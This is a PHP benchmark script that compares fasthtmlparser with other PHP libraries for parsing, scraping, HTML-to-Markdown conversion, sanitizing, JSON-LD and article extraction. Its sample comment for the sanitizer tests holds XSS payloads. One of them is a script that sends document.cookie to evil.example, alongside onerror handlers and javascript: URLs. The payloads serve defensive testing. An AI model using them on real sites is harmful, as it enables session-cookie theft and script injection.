<?php

// Benchmarks of fasthtmlparser against other PHP HTML parsers: parsing pages, scraping records (parse + extract),
// HTML → Markdown against league/html-to-markdown, sanitizing untrusted HTML against HTML Purifier and
// symfony/html-sanitizer, the JSON-LD of a page against Dom\HTMLDocument, DOMDocument and a regular expression
// with json_decode, and the article of a page (Readability) against fivefilters/readability.php and
// andreskrey/readability.php. Every scraper is first checked to return exactly the same records.
//
//   composer install        (in this folder, and in andreskrey/ for andreskrey/readability.php, whose psr/log 1
//                            cannot be installed together with the others)
//   php bench.php [seconds per measurement, default 2] [only: parse, scrape, markdown, sanitize, jsonld or article]
//
// The article is measured on the test pages of Mozilla Readability (github.com/mozilla/readability,
// test/test-pages; not in the repository) when FHP_READABILITY_PAGES names that folder.
//
// JSON-LD is measured on the pages bench/local/jsonld-*.html when there are any (saved product and news pages:
// third-party content, not in the repository); without them on the books page with a product block.
//
// The library itself is loaded from ../src, so the benchmark always runs the working copy.

declare(strict_types=1);

// simple_html_dom 2.0-RC2 passes null to trim() on PHP 8.4
error_reporting(E_ALL & ~E_DEPRECATED);

require __DIR__ . '/vendor/autoload.php';

// andreskrey/readability.php from its own folder; psr/log comes from the vendor above (it uses only NullLogger)
spl_autoload_register(static function (string $class): void {
    $prefix = 'andreskrey\\Readability\\';
    $dir = __DIR__ . '/andreskrey/vendor/andreskrey/readability.php/src/';
    if (str_starts_with($class, $prefix) && is_dir($dir)) {
        require $dir . str_replace('\\', '/', substr($class, strlen($prefix))) . '.php';
    }
});

spl_autoload_register(static function (string $class): void {
    $prefix = 'Z3l\\FastHtmlParser\\';
    if (str_starts_with($class, $prefix)) {
        require __DIR__ . '/../src/' . str_replace('\\', '/', substr($class, strlen($prefix))) . '.php';
    }
});

use League\HTMLToMarkdown\HtmlConverter;
use Symfony\Component\DomCrawler\Crawler;
use Symfony\Component\HtmlSanitizer\HtmlSanitizer;
use Symfony\Component\HtmlSanitizer\HtmlSanitizerConfig;
use Z3l\FastHtmlParser\Html;
use Z3l\FastHtmlParser\HtmlDocument;
use Z3l\FastHtmlParser\HtmlNode;
use Z3l\FastHtmlParser\Query;
use Z3l\FastHtmlParser\Tag;

function read(string $name): string
{
    return file_get_contents(__DIR__ . '/../testdata/' . $name);
}

/** Median time per call in microseconds: batches of calls for about $seconds, after a one-second warm-up. */
function measure(callable $fn, float $seconds): float
{
    $batch = 1;
    for (;;) {
        $t = hrtime(true);
        for ($i = 0; $i < $batch; $i++) {
            $fn();
        }
        if (hrtime(true) - $t > 20_000_000) {
            break;
        }
        $batch *= 2;
    }
    $until = hrtime(true) + 1_000_000_000;
    while (hrtime(true) < $until) {
        $fn(); // warm-up: the JIT compiles the hot paths
    }
    gc_collect_cycles();
    $samples = [];
    $end = hrtime(true) + (int) ($seconds * 1e9);
    while (hrtime(true) < $end) {
        $t = hrtime(true);
        for ($i = 0; $i < $batch; $i++) {
            $fn();
        }
        $samples[] = (hrtime(true) - $t) / 1000 / $batch;
    }
    sort($samples);
    return $samples[intdiv(count($samples), 2)];
}

/** The memory a call needs at its peak, beyond what is in use before it, in bytes (the median of a few calls). */
function peakMemory(callable $fn): int
{
    $samples = [];
    for ($i = 0; $i < 5; $i++) {
        gc_collect_cycles();
        $before = memory_get_usage();
        memory_reset_peak_usage();
        $result = $fn();
        $samples[] = memory_get_peak_usage() - $before;
        unset($result);
    }
    sort($samples);
    return $samples[2];
}

function fmtBytes(int $bytes): string
{
    return $bytes >= 1048576 ? sprintf('%.1f MB', $bytes / 1048576) : sprintf('%d KB', intdiv($bytes, 1024));
}

function fmt(float $us): string
{
    return $us >= 1000 ? sprintf('%.2f ms', $us / 1000) : sprintf('%s μs', number_format($us));
}

function lastWord(string $s): string
{
    $i = strrpos($s, ' ');
    return $i === false ? $s : substr($s, $i + 1);
}

// ----- scrapers: each gives [title, price, rating] for books and [text, author, tags] for quotes -----

/** @return array<string, callable(string): list<list<string>>> */
function bookScrapers(): array
{
    return [
        'fasthtmlparser find' => static fn (string $page): array => array_map(static fn (HtmlNode $pod): array => [
            $pod->find(Query::by(Tag::H3))->find(Query::by(Tag::A))->attr('title'),
            $pod->find(Query::by(Tag::P)->hasClass('price_color'))->text(),
            lastWord($pod->find(Query::by(Tag::P)->hasClass('star-rating'))->attr('class')),
        ], HtmlDocument::parse($page)->findAll(Query::by(Tag::Article)->hasClass('product_pod'))),
        'fasthtmlparser CSS' => static fn (string $page): array => array_map(static fn (HtmlNode $pod): array => [
            $pod->cssFirst('h3 a')->attr('title'),
            $pod->cssFirst('p.price_color')->text(),
            lastWord($pod->cssFirst('p.star-rating')->attr('class')),
        ], HtmlDocument::parse($page)->css('article.product_pod')),
        'fasthtmlparser XPath' => static fn (string $page): array => array_map(static fn (HtmlNode $pod): array => [
            $pod->xpathValue('.//h3/a/@title'),
            $pod->xpathValue(".//p[@class='price_color']"),
            lastWord($pod->xpathValue(".//p[contains(@class,'star-rating')]/@class")),
        ], HtmlDocument::parse($page)->xpath("//article[@class='product_pod']")),
        'Dom\HTMLDocument CSS' => static function (string $page): array {
            $out = [];
            foreach (Dom\HTMLDocument::createFromString($page, LIBXML_NOERROR)->querySelectorAll('article.product_pod') as $pod) {
                $out[] = [
                    $pod->querySelector('h3 a')->getAttribute('title'),
                    trim($pod->querySelector('p.price_color')->textContent),
                    lastWord($pod->querySelector('p.star-rating')->getAttribute('class')),
                ];
            }
            return $out;
        },
        'Dom\HTMLDocument XPath' => static function (string $page): array {
            $doc = Dom\HTMLDocument::createFromString($page, LIBXML_NOERROR | Dom\HTML_NO_DEFAULT_NS);
            $xpath = new Dom\XPath($doc);
            $out = [];
            foreach ($xpath->query("//article[@class='product_pod']") as $pod) {
                $out[] = [
                    $xpath->evaluate('string(.//h3/a/@title)', $pod),
                    trim($xpath->evaluate("string(.//p[@class='price_color'])", $pod)),
                    lastWord($xpath->evaluate("string(.//p[contains(@class,'star-rating')]/@class)", $pod)),
                ];
            }
            return $out;
        },
        'DOMDocument + DOMXPath' => static function (string $page): array {
            $doc = new DOMDocument();
            @$doc->loadHTML('<?xml encoding="UTF-8">' . $page, LIBXML_NOERROR | LIBXML_NOWARNING);
            $xpath = new DOMXPath($doc);
            $out = [];
            foreach ($xpath->query("//article[@class='product_pod']") as $pod) {
                $out[] = [
                    $xpath->evaluate('string(.//h3/a/@title)', $pod),
                    trim($xpath->evaluate("string(.//p[@class='price_color'])", $pod)),
                    lastWord($xpath->evaluate("string(.//p[contains(@class,'star-rating')]/@class)", $pod)),
                ];
            }
            return $out;
        },
        'DomCrawler CSS' => static fn (string $page): array => (new Crawler($page))->filter('article.product_pod')->each(
            static fn (Crawler $pod): array => [
                $pod->filter('h3 a')->attr('title'),
                $pod->filter('p.price_color')->text(),
                lastWord($pod->filter('p.star-rating')->attr('class')),
            ]),
        'DomCrawler XPath' => static fn (string $page): array => (new Crawler($page))->filterXPath("//article[@class='product_pod']")->each(
            static fn (Crawler $pod): array => [
                $pod->filterXPath('.//h3/a')->attr('title'),
                $pod->filterXPath(".//p[@class='price_color']")->text(),
                lastWord($pod->filterXPath(".//p[contains(@class,'star-rating')]")->attr('class')),
            ]),
        'simple_html_dom' => static function (string $page): array {
            $doc = (new simplehtmldom\HtmlDocument())->load($page);
            $out = [];
            foreach ($doc->find('article.product_pod') as $pod) {
                // attribute values come as written: the entities are decoded here
                $out[] = [
                    html_entity_decode($pod->find('h3 a', 0)->title, ENT_QUOTES | ENT_HTML5, 'UTF-8'),
                    trim($pod->find('p.price_color', 0)->plaintext),
                    lastWord($pod->find('p.star-rating', 0)->class),
                ];
            }
            $doc->clear();
            return $out;
        },
    ];
}

/** @return array<string, callable(string): list<list<string>>> */
function quoteScrapers(): array
{
    return [
        'fasthtmlparser find' => static fn (string $page): array => array_map(static fn (HtmlNode $q): array => [
            $q->find(Query::by(Tag::Span)->hasClass('text'))->text(),
            $q->find(Query::by(Tag::Small)->hasClass('author'))->text(),
            implode(',', array_map(static fn (HtmlNode $a): string => $a->text(), $q->findAll(Query::by(Tag::A)->hasClass('tag')))),
        ], HtmlDocument::parse($page)->findAll(Query::by(Tag::Div)->hasClass('quote'))),
        'fasthtmlparser CSS' => static fn (string $page): array => array_map(static fn (HtmlNode $q): array => [
            $q->cssFirst('span.text')->text(),
            $q->cssFirst('small.author')->text(),
            implode(',', array_map(static fn (HtmlNode $a): string => $a->text(), $q->css('a.tag'))),
        ], HtmlDocument::parse($page)->css('div.quote')),
        'Dom\HTMLDocument CSS' => static function (string $page): array {
            $out = [];
            foreach (Dom\HTMLDocument::createFromString($page, LIBXML_NOERROR)->querySelectorAll('div.quote') as $q) {
                $tags = [];
                foreach ($q->querySelectorAll('a.tag') as $a) {
                    $tags[] = trim($a->textContent);
                }
                $out[] = [trim($q->querySelector('span.text')->textContent), trim($q->querySelector('small.author')->textContent), implode(',', $tags)];
            }
            return $out;
        },
        'DomCrawler CSS' => static fn (string $page): array => (new Crawler($page))->filter('div.quote')->each(
            static fn (Crawler $q): array => [
                $q->filter('span.text')->text(),
                $q->filter('small.author')->text(),
                implode(',', $q->filter('a.tag')->each(static fn (Crawler $a): string => $a->text())),
            ]),
        'simple_html_dom' => static function (string $page): array {
            $doc = (new simplehtmldom\HtmlDocument())->load($page);
            $out = [];
            foreach ($doc->find('div.quote') as $q) {
                $tags = [];
                foreach ($q->find('a.tag') as $a) {
                    $tags[] = trim($a->plaintext);
                }
                $out[] = [trim($q->find('span.text', 0)->plaintext), trim($q->find('small.author', 0)->plaintext), implode(',', $tags)];
            }
            $doc->clear();
            return $out;
        },
    ];
}

// ----- parsers -----

/** @return array<string, callable(string): mixed> */
function parsers(): array
{
    return [
        'fasthtmlparser' => static fn (string $p): HtmlDocument => HtmlDocument::parse($p),
        'Dom\HTMLDocument' => static fn (string $p): Dom\HTMLDocument => Dom\HTMLDocument::createFromString($p, LIBXML_NOERROR),
        'DOMDocument' => static function (string $p): DOMDocument {
            $doc = new DOMDocument();
            @$doc->loadHTML('<?xml encoding="UTF-8">' . $p, LIBXML_NOERROR | LIBXML_NOWARNING);
            return $doc;
        },
        'DomCrawler' => static fn (string $p): Crawler => new Crawler($p),
        'simple_html_dom' => static function (string $p): int {
            $doc = (new simplehtmldom\HtmlDocument())->load($p);
            $n = count($doc->nodes);
            $doc->clear();
            return $n;
        },
    ];
}

// ----- HTML → Markdown -----

/** @return array<string, callable(string): string> */
function markdownConverters(): array
{
    // league/html-to-markdown with what a page needs: tags it has no Markdown for are dropped, not kept as HTML,
    // and the head, scripts and styles are left out (fasthtmlparser leaves out what a browser does not show)
    $league = new HtmlConverter(['strip_tags' => true, 'remove_nodes' => 'head script style noscript template svg', 'hard_break' => true]);
    return [
        'fasthtmlparser' => static fn (string $page): string => HtmlDocument::parse($page, 'https://books.toscrape.com/')->markdown(),
        'league/html-to-markdown' => static fn (string $page): string => $league->convert($page),
    ];
}

// ----- Sanitize -----

/** A user comment of 1 KB with the usual tricks in it (the same as SanitizeBenchmarks of the .NET version). */
const COMMENT = '<p>Great post! I <b>really</b> liked the part about <a href="https://example.com/foxes" onclick="track()">foxes</a>.</p>'
    . '<p style="color: red; background: url(javascript:alert(1))">Here is my <i>own</i> list:</p>'
    . '<ul><li>first <img src="x" onerror="alert(1)"></li><li>second <a href="javascript:alert(2)">click</a></li>'
    . "<li>third <script>document.location='https://evil.example/?c='+document.cookie</script></li></ul>"
    . '<blockquote>Quote from the article: <q>foxes are quick</q> &amp; dogs are lazy &lt;3</blockquote>'
    . '<svg><style><img src=x onerror=alert(3)></style></svg><iframe src="https://evil.example"></iframe>'
    . '<p>Thanks, <span class="sig" data-user="42">Jane</span><br>PS: <code>&lt;b&gt;</code> is bold.</p>'
    . '<table><tr><th>Name</th><th>Score</th></tr><tr><td>Fox</td><td>10</td></tr></table><!-- end -->';

/** @return array<string, callable(string): string> */
function sanitizers(): array
{
    // each with its default policy; the definitions of HTML Purifier are made once and cached (in memory here)
    $purifierConfig = HTMLPurifier_Config::createDefault();
    $purifierConfig->set('Cache.DefinitionImpl', null);
    $purifier = new HTMLPurifier($purifierConfig);
    $purifier->purify('<p>warm</p>');
    // symfony/html-sanitizer: the safe elements and attributes of the W3C Sanitizer API, relative links kept; its
    // limit of 20,000 chars of input is lifted (it would cut the pages)
    $symfony = new HtmlSanitizer((new HtmlSanitizerConfig())->allowSafeElements()->allowRelativeLinks()->allowRelativeMedias()
        ->withMaxInputLength(-1));
    return [
        'fasthtmlparser' => static fn (string $page): string => Html::sanitize($page),
        'HTML Purifier' => static fn (string $page): string => $purifier->purify($page),
        'symfony/html-sanitizer' => static fn (string $page): string => $symfony->sanitize($page),
    ];
}

/** @param list<array{string, string}> $pages */
function sanitizePages(array $pages, float $seconds): void
{
    echo "Sanitize untrusted HTML with the default policy (fasthtmlparser: parse + sanitize(); time, and the memory at the peak of a call):\n\n";
    $sanitizers = sanitizers();
    echo '| Page | ' . implode(' | ', array_keys($sanitizers)) . ' | ' . implode(' | ', array_map(static fn (string $n): string => "$n memory", array_keys($sanitizers))) . " |\n";
    echo '|---|' . implode('|', array_fill(0, 2 * count($sanitizers), '---:')) . "|\n";
    foreach ([['comment, 1 KB', COMMENT], ...$pages] as [$label, $page]) {
        $times = [];
        $memory = [];
        foreach ($sanitizers as $sanitize) {
            $times[] = fmt(measure(static fn () => $sanitize($page), $seconds));
            $memory[] = fmtBytes(peakMemory(static fn () => $sanitize($page)));
        }
        echo "| $label | " . implode(' | ', $times) . ' | ' . implode(' | ', $memory) . " |\n";
    }
    echo "\n";
}

// ----- JSON-LD -----

const JSONLD_URL = 'https://example.com/p/1';

/** @return list<array{string, string}> the saved pages with JSON-LD, or the books page with a product block */
function jsonLdPages(string $books): array
{
    $pages = [];
    foreach (glob(__DIR__ . '/local/jsonld-*.html') ?: [] as $file) {
        $html = file_get_contents($file);
        $pages[] = [sprintf('%s, %s', basename($file, '.html'), fmtBytes(strlen($html))), $html];
    }
    return $pages !== [] ? $pages : [['books + JSON-LD, 51 KB', str_replace('</head>', '<script type="application/ld+json">{"@context":"https://schema.org",'
        . '"@type":"Product","name":"A Light in the Attic","offers":{"@type":"Offer","price":"51.77","priceCurrency":"GBP"}}</script></head>', $books)]];
}

/**
 * The block as the others read it: trimmed and without CDATA, then json_decode; no other repairs and no items out of
 * "@graph", so they do less than jsonLd().
 */
function decodeBlock(string $text): mixed
{
    $text = trim($text);
    if (str_starts_with($text, '<![CDATA[')) {
        $text = substr($text, 9);
    }
    if (str_ends_with($text, ']]>')) {
        $text = substr($text, 0, -3);
    }
    return json_decode($text, true, 512, JSON_THROW_ON_ERROR);
}

/** @return array<string, callable(string): int> each gives the number of blocks it read (fasthtmlparser: of items) */
function jsonLdReaders(): array
{
    return [
        'fasthtmlparser' => static fn (string $page): int => count(HtmlDocument::parse($page, JSONLD_URL)->jsonLd()->items),
        'Dom\HTMLDocument + json_decode' => static function (string $page): int {
            $doc = Dom\HTMLDocument::createFromString($page, LIBXML_NOERROR);
            $values = [];
            foreach ($doc->querySelectorAll('script[type="application/ld+json"]') as $script) {
                $values[] = decodeBlock($script->textContent);
            }
            return count($values);
        },
        'DOMDocument + json_decode' => static function (string $page): int {
            $doc = new DOMDocument();
            @$doc->loadHTML($page, LIBXML_NOERROR | LIBXML_COMPACT);
            $values = [];
            foreach ((new DOMXPath($doc))->query('//script[@type="application/ld+json"]') as $script) {
                $values[] = decodeBlock($script->textContent);
            }
            return count($values);
        },
        'regex + json_decode' => static function (string $page): int {
            preg_match_all('~<script[^>]*\btype=["\']application/ld\+json["\'][^>]*>(.*?)</script>~is', $page, $m);
            $values = [];
            foreach ($m[1] as $text) {
                $values[] = decodeBlock($text);
            }
            return count($values);
        },
    ];
}

/** Every reader reads the same blocks (an error is not a faster result). */
function checkJsonLd(array $pages): void
{
    foreach ($pages as [$label, $page]) {
        $data = HtmlDocument::parse($page, JSONLD_URL)->jsonLd();
        $blocks = count(array_unique(array_map(static fn ($i): int => $i->position, $data->items)));
        if ($data->errors !== [] || $blocks === 0) {
            throw new RuntimeException("$label: $blocks blocks, " . count($data->errors) . ' errors');
        }
        foreach (jsonLdReaders() as $name => $read) {
            if ($name !== 'fasthtmlparser' && ($n = $read($page)) !== $blocks) {
                throw new RuntimeException("$label: $name reads $n blocks, fasthtmlparser $blocks");
            }
        }
    }
}

/** @param list<array{string, string}> $pages */
function jsonLdPagesBench(array $pages, float $seconds): void
{
    echo "JSON-LD of a page: HTML → the values of its blocks (fasthtmlparser: parse + jsonLd(); time, and the memory at the peak of a call):\n\n";
    $readers = jsonLdReaders();
    echo '| Page | ' . implode(' | ', array_keys($readers)) . ' | ' . implode(' | ', array_map(static fn (string $n): string => "$n memory", array_keys($readers))) . " |\n";
    echo '|---|' . implode('|', array_fill(0, 2 * count($readers), '---:')) . "|\n";
    foreach ($pages as [$label, $page]) {
        $times = [];
        $memory = [];
        foreach ($readers as $read) {
            $times[] = fmt(measure(static fn () => $read($page), $seconds));
            $memory[] = fmtBytes(peakMemory(static fn () => $read($page)));
        }
        echo "| $label | " . implode(' | ', $times) . ' | ' . implode(' | ', $memory) . " |\n";
    }
    echo "\n";
}

// ----- Article (Readability) -----

const ARTICLE_URL = 'http://fakehost/test/page.html'; // as in Readability's own tests

/** @return array<string, callable(string): ?string> each gives the content of the article, null when it finds none */
function articleExtractors(): array
{
    $extractors = [
        'fasthtmlparser' => static fn (string $page): ?string => HtmlDocument::parse($page, ARTICLE_URL)->article()?->content,
        'fivefilters/readability.php' => static function (string $page): ?string {
            $readability = new fivefilters\Readability\Readability(new fivefilters\Readability\Configuration(
                fixRelativeURLs: true, originalURL: ARTICLE_URL));
            try {
                return $readability->parse($page)->content;
            } catch (fivefilters\Readability\ParseException) {
                return null;
            }
        },
    ];
    if (class_exists(andreskrey\Readability\Readability::class)) {
        $extractors['andreskrey/readability.php'] = static function (string $page): ?string {
            $configuration = new andreskrey\Readability\Configuration();
            $configuration->setFixRelativeURLs(true)->setOriginalURL(ARTICLE_URL);
            $readability = new andreskrey\Readability\Readability($configuration);
            try {
                $readability->parse($page);
                return $readability->getContent();
            } catch (andreskrey\Readability\ParseException) {
                return null;
            }
        };
    }
    return $extractors;
}

/** @return array<string, array{string, string}> the test pages: name => [source, the text Readability.js gives] */
function articlePages(): array
{
    $root = getenv('FHP_READABILITY_PAGES');
    if ($root === false || !is_dir($root)) {
        return [];
    }
    $pages = [];
    foreach (glob("$root/*/source.html") as $file) {
        $dir = dirname($file);
        $pages[basename($dir)] = [file_get_contents($file), Html::toText(file_get_contents("$dir/expected.html"))];
    }
    ksort($pages, SORT_STRING);
    return $pages;
}

/** @return list<string> */
function f1Words(string $text): array
{
    return preg_split('/\W+/u', mb_strtolower($text), -1, PREG_SPLIT_NO_EMPTY);
}

/** How much the words of the text are those of the expected one (F1 of the bags of words). */
function f1(string $actual, string $expected): float
{
    $a = f1Words($actual);
    $e = f1Words($expected);
    if ($a === [] && $e === []) {
        return 1.0;
    }
    $bag = array_count_values($e);
    $common = 0;
    foreach ($a as $w) {
        if (($bag[$w] ?? 0) > 0) {
            $bag[$w]--;
            $common++;
        }
    }
    return $common === 0 ? 0.0 : 2 * $common / (count($a) + count($e));
}

/** @param array<string, array{string, string}> $pages */
function articlePagesBench(array $pages, float $seconds): void
{
    $extractors = articleExtractors();

    // what each one finds: the articles, and how close their text is to the one of Readability.js
    echo "The article of a page (Readability) on the " . count($pages) . " test pages of Mozilla Readability:\n\n";
    echo "| | " . implode(' | ', array_keys($extractors)) . " |\n|---|" . implode('|', array_fill(0, count($extractors), '---:')) . "|\n";
    $found = [];
    $f1 = [];
    $all = [];
    foreach ($extractors as $name => $extract) {
        $found[$name] = 0;
        $sum = 0.0;
        foreach ($pages as [$page, $expected]) {
            $content = $extract($page);
            $found[$name] += $content === null ? 0 : 1;
            $sum += f1($content === null ? '' : Html::toText($content), $expected);
        }
        $f1[$name] = sprintf('%.3f', $sum / count($pages));
        // all the pages one after another: the median of 3 rounds after one to warm up
        $rounds = [];
        for ($r = 0; $r < 4; $r++) {
            gc_collect_cycles();
            $t = hrtime(true);
            foreach ($pages as [$page]) {
                $extract($page);
            }
            $rounds[] = (hrtime(true) - $t) / 1000;
        }
        array_shift($rounds);
        sort($rounds);
        $all[$name] = fmt($rounds[1]);
    }
    echo '| articles found | ' . implode(' | ', $found) . " |\n";
    echo '| text like Readability.js (mean F1 of words) | ' . implode(' | ', $f1) . " |\n";
    echo '| all ' . count($pages) . ' pages, time | ' . implode(' | ', $all) . " |\n\n";

    echo "Time and the memory at the peak of a call (fasthtmlparser: parse + article(); the memory of the libxml / lexbor DOM\n";
    echo "the others build is not counted by PHP):\n\n";
    echo '| Page | ' . implode(' | ', array_keys($extractors)) . ' | ' . implode(' | ', array_map(static fn (string $n): string => "$n memory", array_keys($extractors))) . " |\n";
    echo '|---|' . implode('|', array_fill(0, 2 * count($extractors), '---:')) . "|\n";
    foreach (['hukumusume', 'ietf-1', 'medicalnewstoday', 'telegraph', 'wikipedia-4', 'yahoo-2'] as $name) {
        if (!isset($pages[$name])) {
            continue;
        }
        $page = $pages[$name][0];
        $times = [];
        $memory = [];
        foreach ($extractors as $extract) {
            $times[] = fmt(measure(static fn () => $extract($page), $seconds));
            $memory[] = fmtBytes(peakMemory(static fn () => $extract($page)));
        }
        echo "| $name, " . fmtBytes(strlen($page)) . ' | ' . implode(' | ', $times) . ' | ' . implode(' | ', $memory) . " |\n";
    }
    echo "\n";

    // the quick test of a page
    $t = [];
    foreach ([
        'fasthtmlparser' => static fn (string $page): bool => HtmlDocument::parse($page)->isProbablyReadable(),
        'fivefilters/readability.php' => static fn (string $page): bool => fivefilters\Readability\Readerable::isProbablyReaderable(
            Dom\HTMLDocument::createFromString($page, LIBXML_NOERROR)),
    ] as $name => $test) {
        $readable = 0;
        $rounds = [];
        for ($r = 0; $r < 4; $r++) {
            $readable = 0;
            $start = hrtime(true);
            foreach ($pages as [$page]) {
                $readable += $test($page) ? 1 : 0;
            }
            $rounds[] = (hrtime(true) - $start) / 1000;
        }
        array_shift($rounds);
        sort($rounds);
        $t[] = "$name " . fmt($rounds[1]) . " ($readable readable)";
    }
    echo 'isProbablyReadable (parse included), all ' . count($pages) . ' pages: ' . implode(', ', $t) . "\n\n";
}

function main(array $argv): void
{
    $books = read('books/index.html');
    $quotes = read('quotes/page1.html');
    $laptops = read('webscraper/laptops.html');
    $pages = [
        ['quotes, 11 KB', $quotes],
        ['laptops, 38 KB', $laptops],
        ['books, 51 KB', $books],
        ['books x10, 510 KB', str_repeat($books, 10)],
        ['books without `</li>` `</p>`', str_replace(['</li>', '</p>'], '', $books)],
    ];
    $seconds = isset($argv[1]) ? (float) $argv[1] : 2.0;
    $only = $argv[2] ?? null;

    // the same records from every scraper
    $scrapers = ['books' => bookScrapers(), 'quotes' => quoteScrapers()];
    $pageOf = ['books' => $books, 'quotes' => $quotes];
    foreach ($scrapers as $task => $list) {
        $expected = $list['fasthtmlparser find']($pageOf[$task]);
        $want = $task === 'books' ? 20 : 10;
        if (count($expected) !== $want) {
            throw new RuntimeException("$task: " . count($expected) . ' records');
        }
        foreach ($list as $name => $scrape) {
            $got = $scrape($pageOf[$task]);
            if ($got !== $expected) {
                throw new RuntimeException("$task: $name gives\n" . json_encode($got, JSON_UNESCAPED_UNICODE)
                    . "\ninstead of\n" . json_encode($expected, JSON_UNESCAPED_UNICODE));
            }
        }
    }
    echo "every scraper returns the same records\n";

    // every converter gives the text of the page
    foreach (markdownConverters() as $name => $convert) {
        $markdown = $convert($books);
        if (!str_contains($markdown, 'A Light in the ...') || !str_contains($markdown, '£51.77')) {
            throw new RuntimeException("$name: the books are not in\n$markdown");
        }
    }
    echo "every Markdown converter gives the books\n";

    // every sanitizer keeps the text of the page, and none keeps the script
    foreach (sanitizers() as $name => $sanitize) {
        foreach ([COMMENT, $books] as $page) {
            $ours = strlen(Html::toText(Html::sanitize($page)));
            $safe = $sanitize($page);
            $theirs = strlen(Html::toText($safe));
            if ($theirs < $ours / 2 || $ours < $theirs / 2 || stripos($safe, '<script') !== false || stripos($safe, 'onerror') !== false) {
                throw new RuntimeException("$name: $theirs chars of text, $ours by fasthtmlparser\n$safe");
            }
        }
    }
    echo "every sanitizer keeps the text and drops the scripts\n";

    $jsonLdPages = jsonLdPages($books);
    checkJsonLd($jsonLdPages);
    echo "every JSON-LD reader reads the same blocks\n\n";

    $jit = function_exists('opcache_get_status') ? (opcache_get_status(false)['jit']['on'] ?? false) : false;
    printf("PHP %s (%s, JIT %s); median time per call\n\n", PHP_VERSION, PHP_OS_FAMILY, $jit ? 'on' : 'off');
    if ($only === null || $only === 'parse') {
        parsePages($pages, $seconds);
    }
    if ($only === null || $only === 'scrape') {
        scrapePages($scrapers, $pageOf, $seconds);
    }
    if ($only === null || $only === 'markdown') {
        markdownPages($pages, $seconds);
    }
    if ($only === null || $only === 'sanitize') {
        sanitizePages($pages, $seconds);
    }
    if ($only === null || $only === 'jsonld') {
        jsonLdPagesBench($jsonLdPages, $seconds);
    }
    $articlePages = $only === null || $only === 'article' ? articlePages() : [];
    if ($articlePages !== []) {
        articlePagesBench($articlePages, $seconds);
    }
}

/** @param list<array{string, string}> $pages */
function parsePages(array $pages, float $seconds): void
{
    echo "Parse a page:\n\n";
    $parsers = parsers();
    echo '| Page | ' . implode(' | ', array_keys($parsers)) . " |\n";
    echo '|---|' . implode('|', array_fill(0, count($parsers), '---:')) . "|\n";
    foreach ($pages as [$label, $page]) {
        $cells = [];
        foreach ($parsers as $parse) {
            $cells[] = fmt(measure(static fn () => $parse($page), $seconds));
        }
        echo "| $label | " . implode(' | ', $cells) . " |\n";
    }

    echo "\n";
}

/**
 * @param array<string, array<string, callable(string): list<list<string>>>> $scrapers
 * @param array<string, string> $pageOf
 */
function scrapePages(array $scrapers, array $pageOf, float $seconds): void
{
    echo "Scrape a page (parse + extract the records):\n\n";
    echo "| Task | Time |\n|---|---:|\n";
    foreach ($scrapers as $task => $list) {
        foreach ($list as $name => $scrape) {
            echo "| $task, $name | " . fmt(measure(static fn () => $scrape($pageOf[$task]), $seconds)) . " |\n";
        }
    }
    echo "\n";
}

/** @param list<array{string, string}> $pages */
function markdownPages(array $pages, float $seconds): void
{
    echo "HTML → Markdown (fasthtmlparser: parse + markdown(); time, and the memory at the peak of a call):\n\n";
    $converters = markdownConverters();
    echo '| Page | ' . implode(' | ', array_keys($converters)) . ' | ' . implode(' | ', array_map(static fn (string $n): string => "$n memory", array_keys($converters))) . " |\n";
    echo '|---|' . implode('|', array_fill(0, 2 * count($converters), '---:')) . "|\n";
    foreach ($pages as [$label, $page]) {
        $times = [];
        $memory = [];
        foreach ($converters as $convert) {
            $times[] = fmt(measure(static fn () => $convert($page), $seconds));
            $memory[] = fmtBytes(peakMemory(static fn () => $convert($page)));
        }
        echo "| $label | " . implode(' | ', $times) . ' | ' . implode(' | ', $memory) . " |\n";
    }
    echo "\n";
}

main($argv);
